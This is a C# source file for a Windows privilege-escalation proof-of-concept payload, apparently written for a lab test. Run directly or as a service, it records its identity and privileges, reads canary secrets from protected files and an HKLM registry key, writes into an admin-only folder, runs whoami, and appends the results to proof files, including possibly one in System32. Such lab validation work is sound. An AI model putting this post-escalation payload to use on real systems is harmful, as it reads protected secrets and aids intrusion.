using System.Diagnostics;
using System.Security.Principal;
using System.ServiceProcess;
using System.Text;
using Microsoft.Win32;

namespace EopPayload;

/// <summary>
/// Attacker-chosen synthetic payload. It only writes synthetic markers, its own
/// identity/privileges and the synthetic canary values it can read, and appends
/// one synthetic file under the lab admin-only directory. It performs no real
/// action against any real service, credential, customer data or system.
/// </summary>
internal static class Program
{
    private const string Root = @"C:\eop416r3";

    private static int Main(string[] args)
    {
        string mode = args.Length > 0 ? args[0] : "run";
        if (mode == "svc")
        {
            string name = args.ElementAtOrDefault(1) ?? "EopEsc416R3Payload";
            string proof = args.ElementAtOrDefault(2) ?? string.Empty;
            string sys32 = args.ElementAtOrDefault(3) ?? string.Empty;
            ServiceBase.Run(new PayloadService(name, proof, sys32));
            return 0;
        }

        WriteProof(args.ElementAtOrDefault(1) ?? string.Empty, args.ElementAtOrDefault(2) ?? string.Empty);
        return 0;
    }

    internal static void WriteProof(string proofPath, string sys32Path)
    {
        var sb = new StringBuilder();
        try
        {
            using var wi = WindowsIdentity.GetCurrent();
            string name = wi.Name;
            string sid = wi.User?.Value ?? string.Empty;
            bool isAdminRole = new WindowsPrincipal(wi).IsInRole(WindowsBuiltInRole.Administrator);
            sb.AppendLine("PAYLOAD-MARKER " + DateTime.UtcNow.ToString("O"));
            sb.AppendLine("PAYLOAD_NAME=" + name);
            sb.AppendLine("PAYLOAD_SID=" + sid);
            sb.AppendLine("PAYLOAD_IS_ADMIN_ROLE=" + isAdminRole);
            sb.AppendLine("PAYLOAD_ENV_USER=" + Environment.UserName);
            sb.AppendLine("PAYLOAD_RUNTIME=" + Environment.Version + " RID=" +
                          System.Runtime.InteropServices.RuntimeInformation.RuntimeIdentifier);

            try
            {
                string sys = File.ReadAllText(Path.Combine(Root, "protected", "system-secret.txt")).Trim();
                sb.AppendLine("PAYLOAD_READ_SYSTEM=" + sys);
            }
            catch (Exception ex)
            {
                sb.AppendLine("PAYLOAD_READ_SYSTEM_ERR=" + ex.GetType().Name);
            }
            try
            {
                string admin = File.ReadAllText(Path.Combine(Root, "protected", "admin-secret.txt")).Trim();
                sb.AppendLine("PAYLOAD_READ_ADMIN=" + admin);
            }
            catch (Exception ex)
            {
                sb.AppendLine("PAYLOAD_READ_ADMIN_ERR=" + ex.GetType().Name);
            }
            try
            {
                using var key = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\EOP416R3", false);
                string? reg = key?.GetValue("AdminSecret")?.ToString();
                sb.AppendLine("PAYLOAD_READ_REG=" + reg);
            }
            catch (Exception ex)
            {
                sb.AppendLine("PAYLOAD_READ_REG_ERR=" + ex.GetType().Name);
            }
            try
            {
                string adminOnly = Path.Combine(Root, "protected", "admin-only", "system-created.txt");
                File.AppendAllText(adminOnly, "SYSTEM_PAYLOAD_WROTE " + DateTime.UtcNow.ToString("O") + " " + name + "\n");
                sb.AppendLine("PAYLOAD_WROTE_ADMINONLY=True");
            }
            catch (Exception ex)
            {
                sb.AppendLine("PAYLOAD_WROTE_ADMINONLY_ERR=" + ex.GetType().Name);
            }

            try
            {
                var psi = new ProcessStartInfo("whoami.exe", "/user /priv /groups")
                {
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                };
                using var p = Process.Start(psi)!;
                sb.Append(p.StandardOutput.ReadToEnd());
                p.WaitForExit(15000);
            }
            catch (Exception ex)
            {
                sb.AppendLine("WHOAMI_ERR=" + ex.GetType().Name + ": " + ex.Message);
            }
        }
        catch (Exception ex)
        {
            sb.AppendLine("PROOF_ERR=" + ex.GetType().Name + ": " + ex.Message);
        }

        string text = sb.ToString() + "\n";
        try { if (proofPath.Length > 0) File.AppendAllText(proofPath, text); } catch { }
        try { if (sys32Path.Length > 0) File.AppendAllText(sys32Path, text); } catch { }
    }
}

internal sealed class PayloadService : ServiceBase
{
    private readonly string _proofPath;
    private readonly string _sys32Path;

    public PayloadService(string name, string proofPath, string sys32Path)
    {
        ServiceName = name;
        _proofPath = proofPath;
        _sys32Path = sys32Path;
        AutoLog = false;
    }

    protected override void OnStart(string[] args)
    {
        Program.WriteProof(_proofPath, _sys32Path);
    }

    protected override void OnStop() { }
}
